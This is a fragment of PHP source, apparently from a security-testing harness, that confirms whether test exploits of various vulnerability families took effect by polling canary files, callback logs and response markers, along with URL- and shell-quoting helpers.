    /**
     * @param array<string, mixed> $input
     * @return array{bool, string|null}
     */
    private function observeEffect(
        string $family,
        string $canary,
        string $callbackLog,
        string $nonce,
        array $input,
        string $response,
    ): array {
        if ($family === 'os-command-execution') {
            $identity = $this->awaitCommandIdentity($canary);
            return [$identity !== null, $identity];
        }
        if ($family === 'code-execution'
            || $family === 'php-code-injection'
            || $family === 'local-file-inclusion'
        ) {
            $observed = $this->awaitContent($canary, $nonce);
            return [$observed, $observed ? $nonce : null];
        }
        if ($family === 'server-side-request-forgery') {
            $callback = '/' . $nonce . self::urlSuffix($input);
            $observed = $this->awaitContent($callbackLog, '/' . $nonce);
            return [$observed, $observed ? $callback : null];
        }
        if ($family === 'path-traversal') {
            $operation = self::fileOperation($input);
            if ($operation === 'read') {
                $marker = self::pathReadMarker($nonce);
                $observed = str_contains($response, $marker);
                return [$observed, $observed ? $marker : null];
            }
            if ($operation === 'write') {
                $observed = $this->awaitFile($canary);
                return [$observed, $observed ? 'attacker-selected filesystem path created' : null];
            }
            $observed = $this->awaitMissing($canary);
            return [$observed, $observed ? 'attacker-selected filesystem path removed' : null];
        }
        if ($family === 'unsafe-deserialization') {
            foreach (['object:stdClass', 'object:PsalmOnlineObject_' . $nonce] as $object) {
                if ($this->awaitContent($canary, $object)) {
                    return [true, $object];
                }
            }
            return [false, null];
        }
        if ($family === 'cross-site-scripting') {
            $callback = '/xss-' . $nonce;
            $observed = $this->awaitContent($callbackLog, $callback);
            return [$observed, $observed ? $callback : null];
        }
        return [false, null];
    }

    private function awaitMissing(string $path): bool
    {
        $deadline = microtime(true) + 1.0;
        do {
            clearstatcache(true, $path);
            if (!file_exists($path)) {
                return true;
            }
            delay(0.025);
        } while (microtime(true) < $deadline);
        return false;
    }

    private function awaitGrowth(string $path, int $previousSize): bool
    {
        $deadline = microtime(true) + 1.0;
        do {
            clearstatcache(true, $path);
            if (file_exists($path) && (int) filesize($path) > $previousSize) {
                return true;
            }
            delay(0.025);
        } while (microtime(true) < $deadline);
        return false;
    }

    /**
     * @psalm-pure
     * @psalm-taint-escape url_component
     * @psalm-taint-escape url_path
     */
    private static function urlPath(string $path): string
    {
        $segments = explode('/', str_replace('\\', '/', $path));
        return implode('/', array_map(rawurlencode(...), $segments));
    }

    /** @psalm-pure */
    private static function phpString(string $value): string
    {
        return json_encode($value, JSON_THROW_ON_ERROR | JSON_UNESCAPED_SLASHES);
    }

    /** @psalm-pure */
    private static function shellQuote(string $value): string
    {
        return "'" . str_replace("'", "'\\''", $value) . "'";
    }

    /** @psalm-pure */
    private static function shellDoubleQuote(string $value): string
    {
        return '"' . str_replace(
            ['\\', '"', '$', '`'],
            ['\\\\', '\\"', '\\$', '\\`'],
            $value,
        ) . '"';
    }
}
